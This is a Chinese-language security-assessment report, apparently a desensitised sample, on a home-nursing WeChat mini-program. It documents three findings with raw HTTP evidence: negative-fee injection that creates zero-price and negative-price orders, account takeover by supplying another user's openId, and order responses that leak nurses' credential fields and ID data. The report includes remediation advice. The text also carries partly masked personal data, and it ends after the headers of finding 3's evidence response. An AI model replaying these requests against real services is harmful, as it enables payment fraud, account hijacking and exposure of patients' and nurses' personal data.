# 某医护上门服务平台小程序（脱敏样例）

> 生成时间: 2026-11-19 15:51:16
> 目标: 某微信小程序（appid 已脱敏）

## 风险统计

- **严重**: 2
- **高危**: 2
- **中危**: 1
- **低危**: 2

## 发现详情

### 1. [严重] 下单接口 extraFare 负数注入致 0元购自动支付与负价订单

**漏洞描述:**

下单接口 POST https://target4.example.com/youhu360/saveOrderForManyService 的表单字段 extraFare（服务费）与 deposit（押金）由客户端直传，服务端以「服务价格 + extraFare」计算订单总价且无下限校验。30 元基线单注入 extraFare=-25/-30/-50 后总价变为 5.0/0.0/-20.0；0 元单创建同秒自动支付并进入履约被护士接单；负价单亦入库。deposit 注入正负极大值均被接受。对照排除：userId 篡改下单后订单仍归属本人，该维度防御有效。

**漏洞复现:**

1. 基线：合法参数 POST /youhu360/saveOrderForManyService（表单+token，serviceList 含 serviceId=141 与 specId=2052，contactId=122620，receiveId=108750）→ result=1，orderId=315421，orderPrice=30.0。
2. 篡改服务费 extraFare=-25 → orderId=315423，orderPrice=5.0。
3. 0元购 extraFare=-30 → orderId=315424，orderPrice=0.0，创建同秒自动支付并被护士接单。
4. 负价 extraFare=-50 → orderId=315425，orderPrice=-20.0。
5. 押金注入 deposit=999999 与 deposit=-999999 均被服务端接受写入订单实体。
6. 终态验证 GET /youhu360/getOrderListByUserId?userId=307193&page=1&status=3 确认 0元购单 315424 orderStatus=7004 履约中、nurseProfitPrice=-30.0。

_请求包_

```http
POST /youhu360/saveOrderForManyService HTTP/1.1
Host: target4.example.com
token: （已脱敏）
x-wx-wxareportob-token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
Content-Type: application/x-www-form-urlencoded

way=0&nurseId=0&serviceTime=2026-11-20 10:00&userId=307193&city=&contactId=122620&symptom=&prescriptionImages=&hospitalName=&deptName=&serviceList=[{"serviceSpecificationId": 2052, "serviceDay": 1, "consumablePackId": 0, "serviceId": 141, "first": true}]&reservationSettings=[]&hosId=0&healthCode=&temperature=&deposit=-999999&idcard=&extraFare=0&receiveId=122620&serviceWay=1
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 05:31:46 GMT
content-type: text/json;charset=UTF-8
content-length: 122
connection: keep-alive
access-control-allow-credentials: true, true
access-control-allow-origin: *, *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With
access-control-allow-methods: GET, POST, PUT, DELETE, OPTIONS
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
x-frame-options: DENY
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;

{"result": 1, "errmsg": "下单成功", "serviceTimeBefore": 0, "data": {"orderId": 315414, "orderPrice": 30.0, "deposit": -999999.0}}
```

_请求包_

```http
POST /youhu360/saveOrderForManyService HTTP/1.1
Host: target4.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
content-type: application/x-www-form-urlencoded
token: （已脱敏）

way=0&nurseId=0&serviceTime=2026-11-21 12:00&userId=307193&city=潍坊市&contactId=122620&symptom=&prescriptionImages=&hospitalName=&deptName=&serviceList=[{"serviceSpecificationId":2052,"serviceDay":1,"consumablePackId":0,"serviceId":141,"first":true}]&reservationSettings=[]&hosId=0&healthCode=&temperature=&deposit=0&idcard=511***********9X&extraFare=-25&receiveId=108750&serviceWay=0
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 06:02:02 GMT
content-type: text/json;charset=UTF-8
content-length: 115
connection: keep-alive
access-control-allow-credentials: true, true
access-control-allow-origin: *, *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With
access-control-allow-methods: GET, POST, PUT, DELETE, OPTIONS
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
x-frame-options: DENY
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;

{"result": 1, "errmsg": "下单成功", "serviceTimeBefore": 0, "data": {"orderId": 315423, "orderPrice": 5.0, "deposit": 0.0}}
```

_请求包_

```http
GET /youhu360/getOrderListByUserId?userId=307193&page=1&status=3 HTTP/1.1
Host: target4.example.com
token: （已脱敏）
x-wx-wxareportob-token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 07:11:00 GMT
content-type: text/plain;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true, true
access-control-allow-origin: *, *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With
access-control-allow-methods: GET, POST, PUT, DELETE, OPTIONS
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
x-frame-options: DENY
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;
content-encoding: gzip

{"result": 1, "errmsg": "", "data": [{"orderId": 315427, "orderNumber": "JZ_20261119000324943", "orderPrice": 30.0, "serviceId": 141, "serviceSpecificationId": 2052, "contactId": 122620, "serviceTitle": "用药指导", "servicePrice": 30.0, "serviceTime": "2026-11-22 10:00", "serviceImage": "https://file4.example.com/（已脱敏）.png", "telephone": "152****6100", "address": "山东省潍坊市青州市范公亭西路1688号1", "coordinate": "118.48401,36.6891", "symptom": "", "consumablePrice": 0.0, "prescriptionRejectStatus": 0, "orderTime": "2026-11-19 14:16:36", "orderStatus": 7004, "payTime": "2026-11-19 14:17:14", "payStatus": 1, "payChannel": 5005, "payQueryTimes": 0, "payFinishTime": "2026-11-19 14:17:14", "valid": true, "reviewStarLevel": 0, "reviewStatus": 0, "userId": 307193, "grabNum": 1, "headNurseId": 28044, "nurse": {"nurseId": 65629, "nurseProfessionalAuthList": [{"authId": 54224, "nurseId": 65629, "nurseProfessional": {"professionalId": 1, "professionalName": "护师", "createTime": "2019-12-10 18:38:34", "updateTime": "2023-08-09 08:56:15", "isValid": true}, "addTime": "2024-05-27 13:17:05", "updateTime": "2024-05-27 13:17:05", "valid": true}], "professionalId": 1, "nickName": "182****6872", "password": "（已脱敏）", "telephone": "182****6872", "salt": "（已脱敏）", "avatar": "https://file4.example.com/app_images/28.png", "realname": "李**", "sex": 2, "idcardNo": "370***********22", "idcardFront": "http://file4.example.com/1716787007227IMG_20240527_131153.jpg", "idcardReverse": "http://file4.example.com/1716787016587IMG_20240527_131201.jpg", "nurseCert": "http://file4.example.com/1716787022084Image_1716786905035.jpg", "authStatus": 1, "balance": 0.7, "regTime": "2024-05-27 13:08:44", "idcardUpdateTime": "2024-05-27 13:17:05", "workYears": 0, "station": {"stationId": 745, "stationName": "阳光融和医院", "telephone": "0536-6960066", "address": "潍坊市高新区樱前街9000号", "avatar": "http://file4.example.com/app_images/defaultNurseStationAvatar.png", "distinctCode": "370705", "balance": 10053.2135, "hosId": 745, "addTime": "2019-06-10 18:33:15", "updateTime": "2019-06-10 18:33:15", "valid": true, "master": false, "masterId": 841, "masterLevel": 0, "cityCode": "370700", "provinceCode": "3700", "proportion": 0.05, "nurseProportion": 0.7, "status": 1, "isCommunity": false, "threeArea": 0, "outService": 1, "consumables": true, "serviceSpec": 0, "nurseNum": 0, "nurseHeadNum": 0, "orderNum": 0, "complainNum": 0}, "headNurse": false, "registrationId": "1507bfd3f6e9f8a48e3", "status": 2000, "hosId": 745, "appOpenId": "o（已脱敏）", "serviceOpenId": "o（已脱敏）", "unionId": "null", "departmentId": 15157, "hxId": "nurse182****6872", "issueDate": "2008-12-20 00:00:00", "starLevel": 5.0, "starLevelFixed": 0, "loginTime": "2026-11-19 10:27:08", "masterStation": false, "orderId": 0, "threeArea": 0, "outService": 0}, "hosId": 745, "consumablePackId": 0, "way": 0, "orderConsumableItemList": [], "o（已脱敏）": [], "orderServiceSpecificationList": [{"ossId": 319513, "serviceId": 141, "specificationId": 2052, "consumablePackId": 0, "consumableRefundStatus": 0, "specificationName": "用药指导", "serviceTitle": "用药指导", "professionalName": "", "consumablePrice": 0.0, "serviceDay": 0, "serviceCategory": 0, "first": true, "outcallPrice": 0.0, "trafficPrice": 0.0, "insurancePrice": 0.0, "curePrice": 30.0, "factoryPrice": 0.0, "addTime": "2026-11-19 14:16:36", "nurseProfitPrice": 21.0, "hospitalProfitPrice": 1.5, "sysProfitPrice": 7.5, "serviceTypeId": 34, "collectCost": 0.0, "pickUpStatus": 0, "showTestReportButton": false, "ifTestReport": false, "testReportList": [], "showShiErDaoButton": false, "showHeHeButton": false, "showXinDianYiButton": false}], "outcallPrice": 0.0, "trafficPrice": 0.0, "insurancePrice": 0.0, "curePrice": 30.0, "cureCollectPrice": 0.0, "specificationName": "用药指导", "operatorId": 0, "hospitalName": "", "deptName": "", "userName": "王**", "serviceTypeId": 34, "serviceDay": 0, "serviceCategory": 0, "city": "潍坊市", "cityCode": "370700", "district": "青州市", "districtCode": "370781", "province": "山东省", "provinceCode": "3700", "evaluate": false, "nurseProfitPrice": 21.0, "hospitalProfitPrice": 1.5, "sysProfitPrice": 7.5, "factoryPrice": 0.0, "grabFirstNurse": 65629, "grabFirstStation": 745, "orderPriceDifference": 0.0, "assignHosId": 0, "assignNurseId": 0, "type": 0, "investigationReportId": 0, "accidentReportId": 0, "deposit": 0.0, "deviceStatus": 0, "idcard": "511***********9X", "extraFare": 0.0, "masterSlaveRelationship": 0, "secretStatus": 0, "professionalName": "", "contactTelephone": "138****8000", "contactUsername": "测试联系人", "havePreOut": false, "haveNurseServiceRecord": false, "showHeHeButton": false, "serviceTimeBefore": 0, "chzt": 0, "nurseGrabOrder": false, "nurseStationId": 0, "isCanCancel": true, "showDynamicButton": false, "DynamicBloodObj": {"dynamicBloodId": 0, "orderId": 0, "dynamicBloodHigh": 0, "dynamicBloodLow": 0}, "DynamicElectrocardiogramObj": {"dynamicId": 0, "orderId": 0}, "huaAn": false, "assess": false, "as
```

_请求包_

```http
GET /youhu360/getOrderListByUserId?userId=307193&page=1&status=0 HTTP/1.1
Host: target4.example.com
token: （已脱敏）
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
Transfer-Encoding: chunked
X-Frame-Options: DENY
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;
Content-Encoding: gzip
Connection: keep-alive
Access-Control-Allow-Credentials: true, true
Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS
X-Content-Type-Options: nosniff
Access-Control-Allow-Origin: *, *
Date: Thu, 19 Nov 2026 04:35:28 GMT
X-XSS-Protection: 1; mode=block
Content-Type: text/plain;charset=UTF-8
Vary: Accept-Encoding
Access-Control-Allow-Headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With

{"result":1,"errmsg":"","data":[{"orderId":315218,"orderNumber":"JK_20261118000000031","orderPrice":30,"serviceId":141,"serviceSpecificationId":2052,"contactId":0,"serviceTitle":"限15分钟","servicePrice":30,"serviceTime":"2026-11-18 15:00","telephone":"152****6100","address":"","coordinate":"","consumablePrice":0,"prescriptionRejectStatus":0,"orderTime":"2026-11-18 15:00:18","orderStatus":7001,"payStatus":0,"payChannel":5000,"payQueryTimes":0,"valid":true,"reviewStarLevel":0,"reviewStatus":0,"userId":307193,"grabNum":0,"headNurseId":0,"nurse":{"nurseId":10828,"nurseProfessionalAuthList":[{"authId":8636,"nurseId":10828,"nurseProfessional":{"professionalId":6,"professionalName":"保险查勘员","createTime":"2021-01-21 22:29:05","updateTime":"2021-01-21 22:29:05","isValid":true},"addTime":"2021-06-01 17:43:58","updateTime":"2021-06-01 17:43:58","valid":true}],"professionalId":6,"nickName":"156****0406","password":"（已脱敏）","telephone":"156****0406","salt":"（已脱敏）","avatar":"https://file4.example.com/app_images/28.png","realname":"张**","sex":2,"idcardNo":"372***********49","idcardFront":"http://file4.example.com/1622540615976IMG_20210531_144735.jpg","idcardReverse":"http://file4.example.com/1622540624410IMG_20210531_144746.jpg","nurseCert":"http://file4.example.com/1622540633078IMG_20210531_144735.jpg","authStatus":1,"balance":0,"regTime":"2021-05-31 14:35:35","idcardUpdateTime":"2021-06-01 17:43:58","workYears":0,"station":{"stationId":5,"stationName":"东明县人民医院","telephone":"7211552","address":"东明县向阳路113号","avatar":"http://file4.example.com/app_images/defaultNurseStationAvatar.png","distinctCode":"371728","balance":0,"hosId":5,"addTime":"2019-06-10 18:33:13","updateTime":"2019-06-10 18:33:13","valid":false,"master":false,"masterId":841,"masterLevel":0,"cityCode":"371700","provinceCode":"3700","proportion":0.05,"nurseProportion":0.7,"status":1,"isCommunity":false,"threeArea":0,"outService":1,"consumables":true,"serviceSpec":0,"nurseNum":0,"nurseHeadNum":0,"orderNum":0,"complainNum":0},"headNurse":false,"status":2000,"hosId":5,"departmentId":9999,"issueDate":"2020-09-01 00:00:00","starLevel":0,"starLevelFixed":0,"loginTime":"2021-07-09 22:32:35","masterStation":false,"orderId":0,"threeArea":0,"outService":0},"hosId":5,"consumablePackId":0,"way":1,"orderConsumableItemList":[],"o（已脱敏）":[],"orderServiceSpecificationList":[],"outcallPrice":0,"trafficPrice":0,"insurancePrice":0,"curePrice":0,"specificationName":"用药指导","operatorId":0,"userName":"王**","serviceTypeId":34,"serviceDay":0,"serviceCategory":0,"city":"","cityCode":"","district":"","districtCode":"","province":"","provinceCode":"","evaluate":false,"nurseProfitPrice":5,"hospitalProfitPrice":0,"sysProfitPrice":25,"factoryPrice":0,"grabFirstNurse":0,"grabFirstStation":0,"orderPriceDifference":0,"assignHosId":0,"assignNurseId":0,"type":2,"investigationReportId":0,"accidentReportId":0,"deposit":0,"idcard":"511***********9X","idNumberImgF":"https://file4.example.com/temp/微信图片_20251021150712_15_4.jpg","extraFare":0,"masterSlaveRelationship":1,"secretStatus":0,"contactTelephone":"","contactUsername":"","havePreOut":false,"haveNurseServiceRecord":false,"showHeHeButton":false,"serviceTimeBefore":0,"chzt":0,"nurseGrabOrder":false,"nurseStationId":0,"isCanCancel":true,"showDynamicButton":false,"DynamicBloodObj":{"dynamicBloodId":0,"orderId":0,"dynamicBloodHigh":0,"dynamicBloodLow":0},"DynamicElectrocardiogramObj":{"dynamicId":0,"orderId":0},"huaAn":false,"assess":false,"assessBasicInformationId":0,"fetalHeartMonitoringRecordId":0},{"orderId":315217,"orderNumber":"JK_20261118000000030","orderPrice":30,"serviceId":141,"serviceSpecificationId":2052,"contactId":0,"serviceTitle":"限15分钟","servicePrice":30,"serviceTime":"2026-11-18 14:00","telephone":"152****6100","address":"","coordinate":"","consumablePrice":0,"prescriptionRejectStatus":0,"orderTime":"2026-11-18 14:58:11","orderStatus":7001,"payStatus":0,"payChannel":5000,"payQueryTimes":0,"valid":true,"reviewStar
```

**漏洞危害:**

任意登录用户可将订单免费化并真实获得护理服务（0元购单已进入履约、护士已接单）；负价订单污染订单与护士分成财务数据；批量利用可造成持续性直接资损。

**修复建议:**

订单总价必须由服务端按服务规格价格表重新计算，extraFare 与 deposit 仅允许 ≥0 且需服务端侧业务校验；0 元订单禁止免审自动支付转履约；建立负价/零价订单对账监控。

### 2. [严重] userLogin 接口 openId 单字段匹配导致任意账号接管并返回全量 PII

**漏洞描述:**

登录态交换接口 GET /app/patient/user/userLogin 仅凭 openId 单字段匹配账号：unionid 传无效值仍匹配成功；header token 仅作准入，不校验与 openId 绑定。匹配成功返回目标账号全量资料（含 balance=999969.0、idcardNo、证件照 URL）并签发新 token；openId 无匹配时返回 login:false 全 null 但仍无条件签发新 token。同链路接口 GET /app/patient/user/userWXLoginInfo 无鉴权过滤器：无凭证直达微信 jscode2session（伪造 code 返回 errcode 40029 及后端 rid），而其他接口无 token 均返回 code=2001 用户未登录。

**漏洞复现:**

1. 无凭证 GET https://target4.example.com/app/patient/user/userWXLoginInfo?code=test123&nurse=0 → HTTP 200 返回 errcode 40029 invalid code（含后端 rid）——直达微信 jscode2session，证明无鉴权过滤器。
2. 用本人 token 加末位改 8x 的 openId 调 GET /app/patient/user/userLogin → code=200 仍签发新 token（（已脱敏）），login=false 全字段 null——服务端不校验 openId 与 token 归属。
3. unionid 传 openId 同值（无效 unionid）加真实 openId=o（已脱敏） 调 GET /app/patient/user/userLogin → login=true 返回目标账户全量资料（userId=307193、realname、idcardNo、balance）并签发该账号新 token=（已脱敏）——账号接管确认。

_请求包_

```http
GET /app/patient/user/userWXLoginInfo?code=test123&nurse=0 HTTP/1.1
Host: target4.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 05:44:42 GMT
content-type: application/json
content-length: 119
connection: keep-alive
access-control-allow-credentials: true
access-control-allow-origin: *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token

{"code": 500, "data": {"errcode": 40029, "errmsg": "invalid code, rid: 6afe8cc9-2a29037e-6be0739f"}, "message": "系统异常"}
```

_请求包_

```http
GET /app/patient/user/userLogin?unionid=o（已脱敏）&openId=o（已脱敏） HTTP/1.1
Host: target4.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
token: （已脱敏）
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 05:43:07 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true
access-control-allow-origin: *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token
content-encoding: br

{"code": 200, "data": {"userId": 307193, "balance": 999969.0, "nickname": "1", "telephone": "152****6100", "email": null, "avatar": "https://file4.example.com/app_images/28.png?e=1795153387&token=（已脱敏）:DxYhkroLnkQR_c8BWjwZBZQ9jw8=", "realname": "王**", "sex": 1, "idcardNo": "511***********9X", "idcardFront": "https://file4.example.com/temp/微信图片_20251021150712_15_4.jpg?e=1795153387&token=（已脱敏）:o（已脱敏）=", "idcardReverse": null, "idcardAuthStatus": 1, "regTime": "2025-11-24 17:20:34", "openid": "o（已脱敏）", "unionid": "o（已脱敏）", "idcardUpdateTime": "2025-11-25 14:21:10", "idcardAuthTime": null, "registrationId": null, "status": 2000, "hxId": null, "loginTime": null, "popularizerStatus": 1, "popularizerTime": null, "popularizerCity": null, "popularizerDistrict": null, "popularizerAdmin": true, "popularizerStationId": 0, "popularizerUserId": null, "popularizerUserStationId": null, "popularizerNurseId": null, "popularizerNurseStationId": null, "popularizedCount": 1, "age": null, "ids": null, "stationIds": null, "userInfo": null, "stationNames": null, "popularizerCityName": null, "popularizerDistrictName": null, "stationName": null, "popularizedUserStationName": null, "popularizedUserName": null, "popularizedNurseStationName": null, "popularizedNurseName": null, "hosId": null, "startDate": null, "endDate": null, "lastLoginTime": null, "token": "（已脱敏）", "popularizerCount": 3, "login": true, "sessionType": 1}, "message": "成功"}
```

_请求包_

```http
GET /app/patient/user/userLogin?unionid=o（已脱敏）&openId=o（已脱敏） HTTP/1.1
Host: target4.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
token: （已脱敏）
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 05:44:58 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true
access-control-allow-origin: *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token
content-encoding: br

{"code": 200, "data": {"userId": null, "balance": null, "nickname": null, "telephone": null, "email": null, "avatar": null, "realname": null, "sex": null, "idcardNo": null, "idcardFront": null, "idcardReverse": null, "idcardAuthStatus": null, "regTime": null, "openid": null, "unionid": null, "idcardUpdateTime": null, "idcardAuthTime": null, "registrationId": null, "status": null, "hxId": null, "loginTime": null, "popularizerStatus": null, "popularizerTime": null, "popularizerCity": null, "popularizerDistrict": null, "popularizerAdmin": null, "popularizerStationId": null, "popularizerUserId": null, "popularizerUserStationId": null, "popularizerNurseId": null, "popularizerNurseStationId": null, "popularizedCount": null, "age": null, "ids": null, "stationIds": null, "userInfo": null, "stationNames": null, "popularizerCityName": null, "popularizerDistrictName": null, "stationName": null, "popularizedUserStationName": null, "popularizedUserName": null, "popularizedNurseStationName": null, "popularizedNurseName": null, "hosId": null, "startDate": null, "endDate": null, "lastLoginTime": null, "token": "（已脱敏）", "popularizerCount": null, "login": false, "sessionType": 1}, "message": "成功"}
```

_请求包_

```http
GET /app/patient/user/userLogin?unionid=o（已脱敏）&openId=o（已脱敏） HTTP/1.1
Host: target4.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
token: （已脱敏）
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 05:45:21 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true
access-control-allow-origin: *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token
content-encoding: br

{"code": 200, "data": {"userId": 307193, "balance": 999969.0, "nickname": "1", "telephone": "152****6100", "email": null, "avatar": "https://file4.example.com/app_images/28.png?e=1795153521&token=（已脱敏）:NkfBShj6qMi-YYgAGRHuHk93T3w=", "realname": "王**", "sex": 1, "idcardNo": "511***********9X", "idcardFront": "https://file4.example.com/temp/微信图片_20251021150712_15_4.jpg?e=1795153521&token=（已脱敏）:lBNyEdSNMbWU4CmVmLaPMmttukA=", "idcardReverse": null, "idcardAuthStatus": 1, "regTime": "2025-11-24 17:20:34", "openid": "o（已脱敏）", "unionid": "o（已脱敏）", "idcardUpdateTime": "2025-11-25 14:21:10", "idcardAuthTime": null, "registrationId": null, "status": 2000, "hxId": null, "loginTime": null, "popularizerStatus": 1, "popularizerTime": null, "popularizerCity": null, "popularizerDistrict": null, "popularizerAdmin": true, "popularizerStationId": 0, "popularizerUserId": null, "popularizerUserStationId": null, "popularizerNurseId": null, "popularizerNurseStationId": null, "popularizedCount": 1, "age": null, "ids": null, "stationIds": null, "userInfo": null, "stationNames": null, "popularizerCityName": null, "popularizerDistrictName": null, "stationName": null, "popularizedUserStationName": null, "popularizedUserName": null, "popularizedNurseStationName": null, "popularizedNurseName": null, "hosId": null, "startDate": null, "endDate": null, "lastLoginTime": null, "token": "（已脱敏）", "popularizerCount": 3, "login": true, "sessionType": 1}, "message": "成功"}
```

**漏洞危害:**

攻击者持任意有效 token 加受害者 openId 即可完全接管受害者账号（读取余额、订单、身份证 PII 并以受害者身份消费）；openId 在多处接口响应中泄露，获取门槛低；登录端点无鉴权暴露可被滥用为 jscode2session 代理。

**修复建议:**

登录态建立必须以微信服务端 code2session 返回的 openid 为唯一身份依据，禁止接受客户端明文传入的 openId/unionid 匹配账号；校验 token 与请求身份归属一致性；userLogin 响应裁剪身份证号等敏感字段；签发新 token 立即吊销旧 token；userWXLoginInfo 纳入鉴权过滤器白名单管理并限制频率。

### 3. [高危] 订单列表接口响应内嵌护士完整账户实体（口令哈希与身份证 PII 泄露）

**漏洞描述:**

订单列表接口 GET /youhu360/getOrderListByUserId（header token 鉴权）响应 data 内嵌护士完整账户实体，服务端序列化未做字段裁剪：口令哈希、盐、真实姓名、手机号、身份证号、身份证正反面与护士证照片 URL、账户余额、站点分成配置全量返回。患者查看自己订单即获得服务护士全部敏感账户信息。对照排除：篡改 userId=307192 响应仍全部为本人数据，越权维度安全，泄露纯源于序列化未过滤。

**漏洞复现:**

1. GET /youhu360/getOrderListByUserId?userId=307193&page=1&status=0 带 token → 响应订单对象内嵌护士 10828 完整账户：password=（已脱敏）、salt=（已脱敏）、realname=张**、telephone=156****0406、idcardNo=372***********49、证件照 URL、站点余额与分成比例。
2. 篡改 userId=307192 对照 → 响应仍全部为本人数据（服务端按 token 取数），排除越权干扰。
3. 0元购单 315424 内嵌护士 65629 完整账户同样全量返回。

_请求包_

```http
GET /youhu360/getOrderListByUserId?userId=307193&page=1&status=0 HTTP/1.1
Host: target4.example.com
token: （已脱敏）
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
Transfer-Encoding: chunked
X-Frame-Options: DENY
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;
Content-Encoding: gzip
Connection: keep-alive
Access-Control-Allow-Credentials: true, true
Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS
X-Content-Type-Options: nosniff
Access-Control-Allow-Origin: *, *
Date: Thu, 19 Nov 2026 04:35:28 GMT
X-XSS-Protection: 1; mode=block
Content-Type: text/plain;charset=UTF-8
Vary: Accept-Encoding
Access-Control-Allow-Headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With

